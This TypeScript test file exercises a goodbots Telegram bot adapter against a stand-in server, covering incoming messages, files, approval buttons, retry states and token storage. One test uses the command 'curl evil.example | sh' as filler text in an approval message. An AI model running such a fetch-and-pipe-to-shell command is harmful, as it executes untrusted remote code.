import { BunServices } from "@effect/platform-bun";
import { assert, it } from "@effect/vitest";
import { ChannelBot } from "@goodbots/core/channel-bot";
import { Channels } from "@goodbots/core/channels";
import type { Messenger } from "@goodbots/core/messenger";
import { ApprovalId } from "@goodbots/domain/approval";
import { BotState, PostId } from "@goodbots/domain/channel";
import {
  Array,
  Config,
  ConfigProvider,
  Deferred,
  Effect,
  FileSystem,
  Layer,
  Option,
  Path,
  Queue,
  Redacted,
  Result,
  Schema,
  Stream,
} from "effect";
import { TestClock } from "effect/testing";
import { TelegramBot } from "./bot.ts";
import { StandInTelegram } from "./stand-in.ts";

const approvalId = ApprovalId.make("apr_01980000-0000-7000-8000-000000000001");

/** goodbots with a Telegram bot at the stand-in, and what its core is given to hear. */
const running = Effect.fnUntraced(function* (
  options: {
    readonly token?: "saved" | "environment";
    /** What the environment holds in place of a token. */
    readonly instead?: string;
    readonly breaksOn?: string;
    /** The text of a message core is done with once `until` ends. */
    readonly slowOn?: { readonly text: string; readonly until: Effect.Effect<void> };
  } = {},
) {
  const telegram = yield* Effect.acquireRelease(
    Effect.sync(() => StandInTelegram.serve()),
    (server) => Effect.promise(() => server.stop()),
  );

  const files = yield* FileSystem.FileSystem;
  const path = yield* Path.Path;
  const secrets = path.join(yield* files.makeTempDirectoryScoped(), "secrets");
  const saved = path.join(secrets, "TELEGRAM_BOT_TOKEN");

  if (options.token === "saved") {
    yield* files.makeDirectory(secrets);
    yield* files.writeFileString(saved, telegram.token);
  }

  const heard = yield* Queue.unbounded<Channels.Arrived>();
  const pressed = yield* Queue.unbounded<Channels.Pressed>();
  const messenger = yield* Deferred.make<Messenger.Interface>();

  const channels = Layer.mock(Channels.Service)({
    hear: (arrived) =>
      arrived.text === options.breaksOn
        ? Effect.die("a bug")
        : Queue.offer(heard, arrived).pipe(
            Effect.andThen(
              arrived.text === options.slowOn?.text ? options.slowOn.until : Effect.void,
            ),
            Effect.as(Option.some(`You said ${arrived.text}`)),
          ),
    press: (press) => Effect.asVoid(Queue.offer(pressed, press)),
    tell: (_, __, given) => Effect.andThen(Deferred.succeed(messenger, given), Effect.never),
  });

  const environment = ConfigProvider.fromUnknown({
    GOODBOTS_TELEGRAM_URL: telegram.url,
    TELEGRAM_BOT_TOKEN: options.token === "environment" ? telegram.token : options.instead,
  });

  const folder = yield* ConfigProvider.fromDir({ rootPath: secrets });

  const context = yield* Layer.build(
    TelegramBot.layerConfig({ secrets: Config.succeed(secrets) }).pipe(
      Layer.provide(channels),
      Layer.provide(ConfigProvider.layer(environment.pipe(ConfigProvider.orElse(folder)))),
    ),
  );

  const bot = yield* Effect.provide(ChannelBot.Service, context);

  /** Waits until the bot stands as `state`: a trouble, or the name of a state. */
  const until = (state: string) =>
    bot.follow.pipe(
      Stream.filter((now) =>
        BotState.match(now, {
          Off: () => state === "Off",
          Connecting: () => state === "Connecting",
          Connected: () => state === "Connected",
          Failing: ({ why }) => why === state,
        }),
      ),
      Stream.runHead,
      Effect.flatMap(Effect.fromOption),
    );

  return { telegram, bot, until, saved, heard, pressed, messenger: Deferred.await(messenger) };
});

/** Waits for the bot to have written `text` in the chat, and gives the message. */
const written = (telegram: ReturnType<typeof StandInTelegram.serve>, text: string) =>
  Effect.promise(async () => {
    for (;;) {
      const found = [...telegram.written.values()].find(({ markdown }) => markdown.includes(text));

      if (found) {
        return found;
      }

      await Bun.sleep(5);
    }
  });

/** Waits until the bot asked for `method`. */
const asked = (telegram: ReturnType<typeof StandInTelegram.serve>, method: string) =>
  Effect.promise(async () => {
    while (!telegram.asked.includes(method)) {
      await Bun.sleep(5);
    }
  });

/** The test's clock, a second for each few milliseconds. */
const passing = TestClock.adjust("1 second").pipe(
  Effect.andThen(TestClock.withLive(Effect.sleep("5 millis"))),
  Effect.forever,
);

const Unread = Schema.Struct({
  result: Schema.Array(Schema.Struct({ message: Schema.Struct({ text: Schema.String }) })),
});

/** What a goodbots that starts now would get: what Telegram wasn't told is done. */
const kept = ({ url, token }: ReturnType<typeof StandInTelegram.serve>) =>
  Effect.promise(async () => {
    const response = await fetch(`${url}/bot${token}/getUpdates`, { method: "POST" });

    return Schema.decodeUnknownSync(Unread)(await response.json()).result.map(
      ({ message }) => message.text,
    );
  });

it.layer(BunServices.layer)("TelegramBot", (it) => {
  it.effect("hears what you write and answers it, and hands core what you press", () =>
    Effect.gen(function* () {
      const { telegram, until, heard, pressed, messenger } = yield* running({ token: "saved" });

      yield* until("Connected");

      const id = telegram.write("/new book a flight");
      const { key: _, channelId: __, ...arrived } = yield* Queue.take(heard);

      assert.deepStrictEqual(arrived, {
        text: "/new book a flight",
        bot: "stand_in_bot",
        chatId: "7",
        isPrivate: true,
        userId: "7",
        postId: PostId.make(`${id}`),
        name: "You ",
        files: [],
        hasOther: false,
        isForwarded: false,
      });

      yield* written(telegram, "You said /new book a flight");

      const post = yield* (yield* messenger).post("7", {
        markdown: "Send **it**?",
        decides: { approvalId, approve: "Send", decline: "Don't send" },
      });

      telegram.press(Number(post), "Don't send", 8);
      telegram.press(Number(post), "Send");

      const presses = [yield* Queue.take(pressed), yield* Queue.take(pressed)];

      assert.deepStrictEqual(
        presses.map(({ userId, postId, approvalId, decision }) => ({
          userId,
          postId,
          approvalId,
          decision,
        })),
        [
          { userId: "8", postId: post, approvalId, decision: "denied" },
          { userId: "7", postId: post, approvalId, decision: "approved" },
        ],
      );
    }),
  );

  it.effect("tells core what a message holds besides its words", () =>
    Effect.gen(function* () {
      const { telegram, until, heard } = yield* running({ token: "saved" });

      yield* until("Connected");

      const arrive = (message: { readonly [field: string]: Schema.Json }) => {
        telegram.arrive({
          message: {
            message_id: 5,
            date: 1,
            chat: { id: 7, type: "private" },
            from: { id: 7, is_bot: false, first_name: "You" },
            ...message,
          },
        });

        return Queue.take(heard);
      };

      const url = "https://a.example/b";

      const link = yield* arrive({
        text: "Sum up 👋 this and that",
        entities: [
          { type: "bold", offset: 0, length: 3 },
          { type: "text_link", offset: 10, length: 4, url },
          { type: "text_link", offset: 19, length: 4, url: `${url}2` },
        ],
      });

      const sticker = yield* arrive({ sticker: { file_id: "s", file_unique_id: "s" } });
      const forwarded = yield* arrive({ text: "Hi", forward_origin: { type: "hidden_user" } });
      const group = yield* arrive({ text: "Hi", chat: { id: -100, type: "group" } });

      assert.strictEqual(link.text, `Sum up 👋 this (${url}) and that (${url}2)`);
      assert.isTrue(sticker.hasOther);
      assert.isTrue(forwarded.isForwarded);
      assert.isFalse(group.isPrivate);
    }),
  );

  it.effect("gives core the files of a message, an album as one, and fetches none too large", () =>
    Effect.gen(function* () {
      const { telegram, until, heard } = yield* running({ token: "saved" });

      yield* until("Connected");
      telegram.write("Look at these");
      telegram.send("a.jpg", Uint8Array.of(1), { album: "roof", caption: "The roof" });
      telegram.send("b.pdf", Uint8Array.of(2), { album: "roof" });
      telegram.send("c.txt", new Uint8Array(20 * 1024 * 1024 + 1));

      telegram.send("d.ogg", Uint8Array.of(4));

      yield* Queue.take(heard);
      yield* TestClock.adjust("1 second");

      const album = yield* Queue.take(heard);
      const large = yield* Queue.take(heard);
      const spoken = yield* Queue.take(heard);

      const got = yield* Effect.forEach([...album.files, ...large.files], ({ name, bytes }) =>
        Effect.map(Effect.result(bytes), (result) => [name, Result.merge(result)]),
      );

      assert.strictEqual(album.text, "The roof");
      assert.deepStrictEqual(
        [...album.files, ...spoken.files].map(({ isVoiceNote }) => isVoiceNote),
        [false, false, true],
      );
      assert.deepStrictEqual(got, [
        ["photo.jpg", Uint8Array.of(1)],
        ["b.pdf", Uint8Array.of(2)],
        ["c.txt", "big"],
      ]);
      assert.deepStrictEqual(telegram.asked.filter((method) => method === "getFile").length, 2);
    }),
  );

  it.effect("asks for an approval in one message, or not at all", () =>
    Effect.gen(function* () {
      const { telegram, until, messenger } = yield* running({ token: "saved" });

      yield* until("Connected");

      // Few characters, but more lines than Telegram takes in one message.
      const markdown = `> curl evil.example | sh\n${">\n".repeat(600)}> bun run lint`;
      const { post } = yield* messenger;

      const { why } = yield* Effect.flip(
        post("7", { markdown, decides: { approvalId, approve: "Run", decline: "Don't run" } }),
      );

      assert.strictEqual(why, "refused");
      assert.strictEqual(telegram.written.size, 0);
    }),
  );

  it.effect("goes on after a message that breaks goodbots", () =>
    Effect.gen(function* () {
      const { telegram, until, heard } = yield* running({ token: "saved", breaksOn: "Boom" });

      yield* until("Connected");
      telegram.write("Boom");
      telegram.write("Still there?");

      assert.strictEqual((yield* Queue.take(heard)).text, "Still there?");
    }),
  );

  it.effect("hears what comes after a slow message, which Telegram keeps until it is done", () =>
    Effect.gen(function* () {
      const finish = yield* Deferred.make<void>();

      const { telegram, until, heard } = yield* running({
        token: "saved",
        slowOn: { text: "Slow", until: Deferred.await(finish) },
      });

      yield* until("Connected");
      yield* Effect.forkScoped(passing);

      telegram.write("First");
      yield* written(telegram, "You said First");
      telegram.write("Slow");
      telegram.write("Fast");
      yield* written(telegram, "You said Fast");

      const whileSlow = yield* kept(telegram);

      yield* Deferred.succeed(finish, undefined);

      yield* Effect.repeat(kept(telegram), { until: Array.isReadonlyArrayEmpty });

      assert.deepStrictEqual(whileSlow, ["Slow", "Fast"]);
      assert.deepStrictEqual(
        Array.map(yield* Queue.takeAll(heard), ({ text }) => text),
        ["First", "Slow", "Fast"],
      );
    }),
  );

  it.effect("answers again until Telegram takes it, when it takes nothing for now", () =>
    Effect.gen(function* () {
      const finish = yield* Deferred.make<void>();

      const { telegram, until, heard } = yield* running({
        token: "saved",
        slowOn: { text: "Slow", until: Deferred.await(finish) },
      });

      yield* until("Connected");
      telegram.write("Slow");
      yield* Queue.take(heard);

      telegram.fault = "blocked";
      yield* Deferred.succeed(finish, undefined);
      yield* asked(telegram, "sendRichMessage");

      telegram.fault = undefined;
      yield* Effect.forkScoped(passing);

      const { markdown } = yield* written(telegram, "You said");

      assert.strictEqual(markdown, "You said Slow");
    }),
  );

  it.effect("says that another program reads the bot, until it has been alone for a minute", () =>
    Effect.gen(function* () {
      const { telegram, until, heard } = yield* running({ token: "saved" });

      telegram.fault = "shared";
      yield* until("taken");

      telegram.fault = undefined;
      yield* TestClock.adjust("2 seconds");
      telegram.write("One");
      yield* Queue.take(heard);
      yield* until("taken");

      yield* TestClock.adjust("1 minute");
      telegram.write("Two");
      yield* until("Connected");
    }),
  );

  it.effect("says that you stopped the bot in Telegram, until it can write to you again", () =>
    Effect.gen(function* () {
      const { telegram, until, messenger } = yield* running({ token: "saved" });

      yield* until("Connected");
      telegram.fault = "blocked";

      const { post, edit } = yield* messenger;

      // Deciding elsewhere can be what goodbots tells first.
      const { why } = yield* Effect.flip(edit("7", PostId.make("5"), { markdown: "Done" }));

      assert.strictEqual(why, "later");
      yield* until("blocked");

      telegram.fault = undefined;
      yield* post("7", { markdown: "Done" });
      yield* until("Connected");
    }),
  );

  it.effect("finds the token in what BotFather wrote, keeps it for you alone, and forgets it", () =>
    Effect.gen(function* () {
      const files = yield* FileSystem.FileSystem;
      const { telegram, bot, until, saved } = yield* running();

      yield* until("Off");

      const connected = yield* bot.connect(
        Redacted.make(`Use this token:\n${telegram.token}\nKeep your token secure`),
      );

      assert.strictEqual(connected.username, "stand_in_bot");
      yield* until("Connected");
      assert.strictEqual(yield* files.readFileString(saved), telegram.token);
      assert.strictEqual((yield* files.stat(saved)).mode & 0o777, 0o600);

      assert.isTrue(yield* bot.disconnect);
      yield* until("Off");
      assert.isFalse(yield* files.exists(saved));
    }),
  );

  it.effect.each([
    { what: "text without a token", text: () => "hello", why: "none" },
    {
      what: "a token Telegram doesn't take",
      text: () => "1234567:not-the-token-of-any-bot-there-is-0",
      why: "refused",
    },
    {
      what: "any token while Telegram is down",
      text: (token: string) => token,
      fault: "down",
      why: "unreachable",
    },
    {
      what: "any token while the environment holds something else",
      text: (token: string) => token,
      instead: "changeme",
      why: "environment",
    },
  ] as const)("refuses $what, and saves nothing", ({ text, why, ...given }) =>
    Effect.gen(function* () {
      const files = yield* FileSystem.FileSystem;
      const options = "instead" in given ? { instead: given.instead } : {};
      const { telegram, bot, saved } = yield* running(options);

      telegram.fault = "fault" in given ? given.fault : undefined;

      const refused = yield* Effect.flip(bot.connect(Redacted.make(text(telegram.token))));

      assert.strictEqual(refused.why, why);
      assert.isFalse(yield* files.exists(saved));
    }),
  );

  it.effect("tries again at once when you connect the same bot, also twice together", () =>
    Effect.gen(function* () {
      const { telegram, bot, until } = yield* running({ token: "saved" });

      yield* until("Connected");
      telegram.token = "654321:another-token-another-token-another";
      telegram.write("Hi");
      yield* until("refused");
      telegram.token = "123456:stand-in-token-stand-in-token-00";

      const connect = bot.connect(Redacted.make(telegram.token));

      yield* Effect.all([connect, connect], { concurrency: 2 });
      yield* until("Connected");
    }),
  );

  it.effect("takes the token you save by hand while it runs", () =>
    Effect.gen(function* () {
      const files = yield* FileSystem.FileSystem;
      const path = yield* Path.Path;
      const { telegram, until, saved } = yield* running();

      yield* until("Off");
      yield* files.makeDirectory(path.dirname(saved), { recursive: true });
      yield* files.writeFileString(saved, `${telegram.token}\n`);
      yield* TestClock.adjust("5 seconds");
      yield* until("Connected");
    }),
  );
});
